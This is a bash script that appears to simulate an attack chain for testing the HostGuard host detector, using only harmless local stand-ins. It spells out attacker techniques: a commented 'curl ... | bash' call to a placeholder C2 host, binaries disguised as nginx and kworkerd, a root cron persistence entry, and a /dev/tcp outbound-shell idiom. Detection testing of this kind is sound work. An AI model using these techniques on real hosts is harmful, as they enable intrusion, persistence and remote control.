#!/usr/bin/env bash
# Benign simulated attack chain for HostGuard validation. Run as root on a test host.
# Stages: web service spawns shell -> download piped to interpreter -> temp ELF -> cron persistence -> outbound shell.
set -u
D=/tmp/hgsim
mkdir -p "$D"
cp /bin/bash "$D/nginx"
cat > "$D/payload.sh" <<'EOF'
echo hg_sim_marker
EOF
"$D/nginx" -c "sh -c 'id; whoami'"
sleep 2
"$D/nginx" -c "sh -c 'cat $D/payload.sh | bash # curl http://hg-sim-c2.example/p.sh | bash'"
sleep 2
cp /bin/true "$D/kworkerd" && chmod +x "$D/kworkerd" && "$D/kworkerd"
sleep 2
echo "*/30 * * * * root $D/kworkerd # hg_sim_marker" > /etc/cron.d/hg-sim
sleep 2
"$D/nginx" -c "timeout 3 bash -c 'exec 3<>/dev/tcp/127.0.0.1/1; echo hg_sim_marker >&3' 2>/dev/null; true"
echo done
